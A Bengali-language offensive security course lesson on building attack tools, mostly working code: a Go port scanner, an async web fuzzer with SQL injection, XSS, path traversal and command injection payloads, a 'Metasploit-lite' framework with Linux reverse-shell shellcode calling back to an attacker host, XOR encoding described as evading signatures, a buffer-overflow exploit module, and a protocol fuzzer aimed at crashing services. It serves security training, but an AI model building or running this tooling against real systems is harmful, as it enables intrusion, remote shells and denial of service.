# ক্লাস ২৪: Custom Tool Development — Scanners, Fuzzers, Exploit Frameworks 🔧

> **লেভেল:** Elite | **পূর্বশর্ত:** Python, Go, C, networking, sockets

---

## 🎯 এই ক্লাসে যা শিখব

- Custom port scanner (Masscan-style)
- Service fingerprinter
- Web fuzzer (ffuf-style)
- Custom exploit framework (Metasploit-lite)
- Protocol fuzzer (boofuzz)
- Shellcode runner/tester
- Payload encoder/obfuscator
- CI/CD integration জন্য automation

---

## 🔍 Custom Port Scanner (Go)

```go
// Ultra-fast concurrent port scanner
package main

import (
    "fmt"
    "net"
    "sync"
    "time"
    "os"
    "strconv"
)

type ScanResult struct {
    Port    int
    Open    bool
    Banner  string
}

func scanPort(host string, port int, timeout time.Duration) ScanResult {
    target := fmt.Sprintf("%s:%d", host, port)
    conn, err := net.DialTimeout("tcp", target, timeout)

    if err != nil {
        return ScanResult{Port: port, Open: false}
    }
    defer conn.Close()

    // Banner grab
    conn.SetDeadline(time.Now().Add(2 * time.Second))
    banner := make([]byte, 1024)
    n, _ := conn.Read(banner)

    return ScanResult{
        Port:   port,
        Open:   true,
        Banner: string(banner[:n]),
    }
}

func masscan(host string, startPort, endPort int, concurrency int) []ScanResult {
    var (
        wg      sync.WaitGroup
        mu      sync.Mutex
        results []ScanResult
    )

    semaphore := make(chan struct{}, concurrency)

    for port := startPort; port <= endPort; port++ {
        wg.Add(1)
        semaphore <- struct{}{}

        go func(p int) {
            defer wg.Done()
            defer func() { <-semaphore }()

            result := scanPort(host, p, 500*time.Millisecond)
            if result.Open {
                mu.Lock()
                results = append(results, result)
                fmt.Printf("[+] %s:%d OPEN | Banner: %q\n", host, p, result.Banner[:min(len(result.Banner), 50)])
                mu.Unlock()
            }
        }(port)
    }

    wg.Wait()
    return results
}

func min(a, b int) int {
    if a < b { return a }
    return b
}

func main() {
    if len(os.Args) < 3 {
        fmt.Println("Usage: scanner <host> <start_port> [end_port] [concurrency]")
        os.Exit(1)
    }

    host := os.Args[1]
    startPort, _ := strconv.Atoi(os.Args[2])
    endPort := startPort
    concurrency := 1000

    if len(os.Args) >= 4 {
        endPort, _ = strconv.Atoi(os.Args[3])
    }
    if len(os.Args) >= 5 {
        concurrency, _ = strconv.Atoi(os.Args[4])
    }

    fmt.Printf("[*] Scanning %s:%d-%d with %d concurrent threads\n", host, startPort, endPort, concurrency)
    start := time.Now()
    results := masscan(host, startPort, endPort, concurrency)
    fmt.Printf("\n[+] Found %d open ports in %.2fs\n", len(results), time.Since(start).Seconds())
}
```

---

## 🕷️ Web Fuzzer (Python)

```python
#!/usr/bin/env python3
"""
Custom Web Fuzzer — ffuf-style
Directory/file discovery, parameter fuzzing, vhost fuzzing
"""

import asyncio
import aiohttp
import sys
from pathlib import Path
from dataclasses import dataclass
from typing import Optional

@dataclass
class FuzzResult:
    url: str
    status: int
    size: int
    words: int
    lines: int
    redirect: Optional[str] = None

class WebFuzzer:
    def __init__(self, url: str, wordlist: str, concurrency: int = 100,
                 filter_codes: list = None, match_codes: list = None):
        self.url = url
        self.wordlist = wordlist
        self.concurrency = concurrency
        self.filter_codes = filter_codes or [404]
        self.match_codes = match_codes
        self.results = []
        self.session: Optional[aiohttp.ClientSession] = None

    async def fuzz_word(self, word: str) -> Optional[FuzzResult]:
        target = self.url.replace("FUZZ", word.strip())

        try:
            async with self.session.get(
                target,
                allow_redirects=False,
                ssl=False,
                timeout=aiohttp.ClientTimeout(total=10)
            ) as resp:
                body = await resp.text(errors='ignore')

                status = resp.status
                if status in self.filter_codes:
                    return None
                if self.match_codes and status not in self.match_codes:
                    return None

                words = len(body.split())
                lines = body.count('\n')
                size = len(body)
                redirect = resp.headers.get('Location')

                result = FuzzResult(target, status, size, words, lines, redirect)
                self._print_result(result)
                return result

        except (aiohttp.ClientError, asyncio.TimeoutError):
            return None

    def _print_result(self, r: FuzzResult):
        redirect_str = f" → {r.redirect}" if r.redirect else ""
        print(f"[{r.status}] {r.size:>8}B  {r.words:>6}W  {r.lines:>5}L  {r.url}{redirect_str}")

    async def run(self):
        words = Path(self.wordlist).read_text(errors='ignore').splitlines()
        print(f"[*] Fuzzing {self.url} with {len(words)} words | concurrency: {self.concurrency}")
        print(f"[*] Filter: {self.filter_codes}\n")
        print(f"{'Status':>8}  {'Size':>8}  {'Words':>6}  {'Lines':>5}  URL")
        print("-" * 80)

        connector = aiohttp.TCPConnector(limit=self.concurrency, ssl=False)
        self.session = aiohttp.ClientSession(connector=connector)

        semaphore = asyncio.Semaphore(self.concurrency)

        async def bounded_fuzz(word):
            async with semaphore:
                result = await self.fuzz_word(word)
                if result:
                    self.results.append(result)

        await asyncio.gather(*[bounded_fuzz(w) for w in words])
        await self.session.close()

        print(f"\n[+] Done! Found {len(self.results)} results.")
        return self.results


# Advanced: Parameter Fuzzer (SQLi/XSS/SSTI detection)
class ParameterFuzzer:
    PAYLOADS = {
        "sqli": ["'", "\"", "' OR '1'='1", "'; DROP TABLE users;--", "1 AND 1=1"],
        "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)"],
        "ssti": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"],
        "lfi": ["../../../etc/passwd", "....//....//etc/passwd", "%2e%2e%2f%2e%2e%2fetc/passwd"],
        "cmd": [";id", "| id", "&& id", "`id`", "$(id)"],
    }

    async def fuzz_params(self, url: str, params: dict) -> list:
        """Fuzz all parameters with all payload categories"""
        vulnerabilities = []

        async with aiohttp.ClientSession() as session:
            for param_name in params:
                for vuln_type, payloads in self.PAYLOADS.items():
                    for payload in payloads:
                        test_params = params.copy()
                        test_params[param_name] = payload

                        try:
                            async with session.get(url, params=test_params) as resp:
                                body = await resp.text()

                                # Check for vulnerability signatures
                                if self._check_vuln(vuln_type, payload, body, resp.status):
                                    vuln = {
                                        "type": vuln_type,
                                        "param": param_name,
                                        "payload": payload,
                                        "url": str(resp.url)
                                    }
                                    vulnerabilities.append(vuln)
                                    print(f"[VULN] {vuln_type.upper()} in param '{param_name}': {payload}")

                        except Exception:
                            pass

        return vulnerabilities

    def _check_vuln(self, vuln_type: str, payload: str, body: str, status: int) -> bool:
        signatures = {
            "sqli": ["sql syntax", "mysql_fetch", "ORA-", "sqlite_", "pg_query", "SQL Server"],
            "xss": [payload],  # Payload reflected
            "ssti": ["49"],  # 7*7=49
            "lfi": ["root:x:0:0", "bin:x:"],
            "cmd": ["uid=", "gid=", "groups="],
        }
        return any(sig.lower() in body.lower() for sig in signatures.get(vuln_type, []))


# Usage
if __name__ == "__main__":
    fuzzer = WebFuzzer(
        url="http://target.com/FUZZ",
        wordlist="/usr/share/wordlists/dirb/common.txt",
        concurrency=200,
        filter_codes=[404, 403]
    )
    asyncio.run(fuzzer.run())
```

---

## 🏗️ Mini Exploit Framework (Python)

```python
#!/usr/bin/env python3
"""
Mini Exploit Framework — Metasploit-lite
Module-based exploit system with payload generation
"""

import socket
import struct
from abc import ABC, abstractmethod
from typing import Optional

# Base exploit module
class ExploitModule(ABC):
    NAME = "Unknown"
    DESCRIPTION = ""
    CVE = ""
    PLATFORM = ""
    ARCH = "x86_64"

    def __init__(self):
        self.options = {
            "RHOST": {"value": None, "required": True, "desc": "Target host"},
            "RPORT": {"value": None, "required": True, "desc": "Target port"},
            "LHOST": {"value": None, "required": False, "desc": "Local host (for reverse shell)"},
            "LPORT": {"value": 4444, "required": False, "desc": "Local port"},
        }
        self.payload = None

    def set_option(self, name: str, value):
        if name in self.options:
            self.options[name]["value"] = value

    def get_option(self, name: str):
        return self.options[name]["value"]

    def check_required(self) -> bool:
        for name, opt in self.options.items():
            if opt["required"] and opt["value"] is None:
                print(f"[-] Required option not set: {name}")
                return False
        return True

    @abstractmethod
    def exploit(self):
        pass

    def show_options(self):
        print(f"\nModule: {self.NAME}")
        print(f"CVE: {self.CVE}\n")
        print(f"{'Name':<15} {'Value':<20} {'Required':<10} {'Description'}")
        print("-" * 60)
        for name, opt in self.options.items():
            print(f"{name:<15} {str(opt['value']):<20} {str(opt['required']):<10} {opt['desc']}")


# Shellcode payloads
class Shellcode:
    @staticmethod
    def linux_x64_reverse_shell(lhost: str, lport: int) -> bytes:
        """Linux x86_64 reverse shell shellcode"""
        # Encode IP and port
        ip_bytes = socket.inet_aton(lhost)
        port_bytes = struct.pack("!H", lport)

        # Template shellcode (educational - simplified)
        shellcode = (
            b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01"  # socket(AF_INET, SOCK_STREAM, 0)
            b"\x5e\x0f\x05\x48\x97"                    # syscall, save fd
            b"\x48\xb9\x02\x00"                        # struct sockaddr_in
            + port_bytes +                              # port
            ip_bytes +                                  # IP
            b"\x00\x00\x51\x48\x89\xe6"               # push struct, rsi=ptr
            b"\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"      # connect()
            b"\x6a\x03\x5e\x48\xff\xce"               # dup2 loop
            b"\x6a\x21\x58\x0f\x05\x75\xf6"
            b"\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69"  # execve /bin/sh
            b"\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7"
            b"\x57\x54\x5e\x0f\x05"
        )
        return shellcode

    @staticmethod
    def encode_xor(shellcode: bytes, key: int = 0xAA) -> bytes:
        """XOR encode shellcode to evade basic signatures"""
        return bytes(b ^ key for b in shellcode)

    @staticmethod
    def to_c_array(shellcode: bytes) -> str:
        """Convert shellcode to C byte array"""
        hex_bytes = ", ".join(f"0x{b:02x}" for b in shellcode)
        return f'unsigned char shellcode[] = {{\n    {hex_bytes}\n}};'


# Example exploit module
class BufferOverflowExploit(ExploitModule):
    NAME = "Generic Buffer Overflow Exploit"
    DESCRIPTION = "Stack-based buffer overflow with RET overwrite"
    CVE = "CVE-XXXX-XXXX"

    def __init__(self):
        super().__init__()
        self.options["OFFSET"] = {"value": 128, "required": True, "desc": "Buffer offset to EIP"}
        self.options["BADCHARS"] = {"value": "\\x00", "required": False, "desc": "Bad characters"}

    def exploit(self):
        if not self.check_required():
            return False

        host = self.get_option("RHOST")
        port = self.get_option("RPORT")
        offset = self.get_option("OFFSET")
        lhost = self.get_option("LHOST")
        lport = self.get_option("LPORT")

        # Generate payload
        shellcode = Shellcode.linux_x64_reverse_shell(lhost, lport)
        encoded = Shellcode.encode_xor(shellcode)

        # Build exploit buffer
        nop_sled = b"\x90" * 16
        payload = b"A" * offset                    # Padding
        payload += struct.pack("<Q", 0xdeadbeef)  # Return address (EIP/RIP)
        payload += nop_sled                        # NOP sled
        payload += encoded                         # Shellcode

        print(f"[*] Sending payload ({len(payload)} bytes) to {host}:{port}")
        print(f"[*] Shellcode: {len(encoded)} bytes (XOR encoded)")

        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((host, port))
            s.send(payload)
            s.close()
            print("[+] Payload sent! Check listener...")
            return True
        except Exception as e:
            print(f"[-] Exploit failed: {e}")
            return False


# Framework console
class ExploitConsole:
    def __init__(self):
        self.modules = {
            "exploits/generic/bof": BufferOverflowExploit,
        }
        self.current_module = None

    def run(self):
        print("MiniSploit Framework v0.1 - Educational Use Only")
        print("Type 'help' for commands\n")

        while True:
            prompt = f"msf6 {'> ' if not self.current_module else f'({self.current_module.NAME}) > '}"

            try:
                cmd = input(prompt).strip().split()
            except (EOFError, KeyboardInterrupt):
                print("\nExiting...")
                break

            if not cmd:
                continue

            if cmd[0] == "use" and len(cmd) > 1:
                if cmd[1] in self.modules:
                    self.current_module = self.modules[cmd[1]]()
                    print(f"[*] Module: {self.current_module.NAME}")
                else:
                    print(f"[-] Module not found: {cmd[1]}")

            elif cmd[0] == "show" and cmd[1] == "options" and self.current_module:
                self.current_module.show_options()

            elif cmd[0] == "set" and len(cmd) >= 3 and self.current_module:
                self.current_module.set_option(cmd[1], cmd[2])
                print(f"[*] {cmd[1]} => {cmd[2]}")

            elif cmd[0] == "run" and self.current_module:
                self.current_module.exploit()

            elif cmd[0] == "help":
                print("use <module>  - Select module")
                print("show options  - Show module options")
                print("set <opt> <val> - Set option")
                print("run           - Execute exploit")

            elif cmd[0] == "exit":
                break


if __name__ == "__main__":
    console = ExploitConsole()
    console.run()
```

---

## 📡 Protocol Fuzzer

```python
#!/usr/bin/env python3
"""Custom Protocol Fuzzer for network services"""

import socket
import time
import itertools
from typing import Generator

class ProtocolFuzzer:

    FUZZ_STRINGS = [
        b"A" * 100, b"A" * 500, b"A" * 1000, b"A" * 5000,
        b"\xff" * 100,
        b"\x00" * 100,
        b"%" * 100,
        b"../../../etc/passwd",
        b"' OR '1'='1",
        b"<script>alert(1)</script>",
        b"\r\n" * 50,
        b"\n" * 500,
        bytes(range(256)),  # All byte values
    ]

    def __init__(self, host: str, port: int, proto: str = "tcp"):
        self.host = host
        self.port = port
        self.proto = proto
        self.crash_detected = False

    def send_payload(self, payload: bytes, timeout: float = 3.0) -> tuple:
        """Send payload and return (success, response)"""
        try:
            if self.proto == "tcp":
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

            s.settimeout(timeout)
            s.connect((self.host, self.port))
            s.send(payload)

            try:
                response = s.recv(4096)
            except socket.timeout:
                response = b""

            s.close()
            return True, response

        except ConnectionRefusedError:
            return False, b"CONNECTION_REFUSED"
        except Exception as e:
            return False, str(e).encode()

    def fuzz(self, template: bytes = b"FUZZ"):
        """Fuzz service by replacing FUZZ marker with payloads"""
        print(f"[*] Fuzzing {self.host}:{self.port} ({self.proto})")
        print(f"[*] Template: {template[:50]}")

        # Test connectivity first
        success, _ = self.send_payload(b"TEST\r\n")
        if not success:
            print(f"[-] Cannot connect to {self.host}:{self.port}")
            return

        print(f"[+] Connection OK, starting fuzzing...\n")

        for i, fuzz_str in enumerate(self.FUZZ_STRINGS):
            payload = template.replace(b"FUZZ", fuzz_str)
            success, response = self.send_payload(payload)

            status = "OK" if success else "DEAD"
            print(f"[{i:04d}] Payload: {repr(fuzz_str[:30])} | Status: {status} | Response: {repr(response[:50])}")

            if not success:
                print(f"\n[!] POSSIBLE CRASH DETECTED with payload #{i}!")
                print(f"[!] Payload: {repr(fuzz_str)}")
                self.crash_detected = True
                break

            time.sleep(0.1)  # Rate limiting

        if self.crash_detected:
            print("\n[+] Service crashed! Begin manual exploitation.")
        else:
            print("\n[*] Fuzzing complete. No crashes detected.")


# HTTP Protocol Fuzzer
class HTTPFuzzer(ProtocolFuzzer):

    HTTP_METHODS = [b"GET", b"POST", b"PUT", b"DELETE", b"OPTIONS", b"TRACE", b"CONNECT"]

    def fuzz_http(self, path: str = "/"):
        """Fuzz HTTP headers and methods"""
        # Method fuzzing
        for method in self.HTTP_METHODS:
            request = method + b" " + path.encode() + b" HTTP/1.1\r\nHost: " + self.host.encode() + b"\r\n\r\n"
            success, response = self.send_payload(request)
            print(f"[{method.decode():>10}] {path}: {response[:50]}")

        # Header fuzzing
        for fuzz_str in self.FUZZ_STRINGS[:5]:
            request = b"GET " + path.encode() + b" HTTP/1.1\r\n"
            request += b"Host: " + fuzz_str + b"\r\n"
            request += b"User-Agent: " + fuzz_str + b"\r\n\r\n"
            success, response = self.send_payload(request)
            print(f"[HEADER_FUZZ] size={len(fuzz_str)}: {'OK' if success else 'CRASH!'}")
```

---

## 🛠️ Tool Development Best Practices

```bash
# Project structure for security tools
my_tool/
├── main.go / main.py
├── modules/
│   ├── scanner/
│   ├── fuzzer/
│   └── exploit/
├── payloads/
│   ├── shellcode/
│   └── wordlists/
├── tests/
├── README.md
└── Dockerfile  # Reproducible environment

# Go build for multiple platforms
GOOS=linux GOARCH=amd64 go build -o mytool-linux
GOOS=windows GOARCH=amd64 go build -o mytool.exe
GOOS=darwin GOARCH=arm64 go build -o mytool-macos

# Python packaging
pip install pyinstaller
pyinstaller --onefile mytool.py  # Single executable

# Docker for isolated testing
docker run --rm -it --network=host ubuntu:22.04 bash
```

---

## ✅ চেকলিস্ট

- [ ] Go-তে concurrent port scanner লিখেছি
- [ ] Python async web fuzzer implement করেছি
- [ ] Custom exploit module framework তৈরি করেছি
- [ ] Shellcode generate ও encode করতে পারি
- [ ] Protocol fuzzer দিয়ে service crash করেছি
- [ ] Tool cross-platform build করতে পারি
- [ ] GitHub-এ tool publish করেছি (documentation সহ)
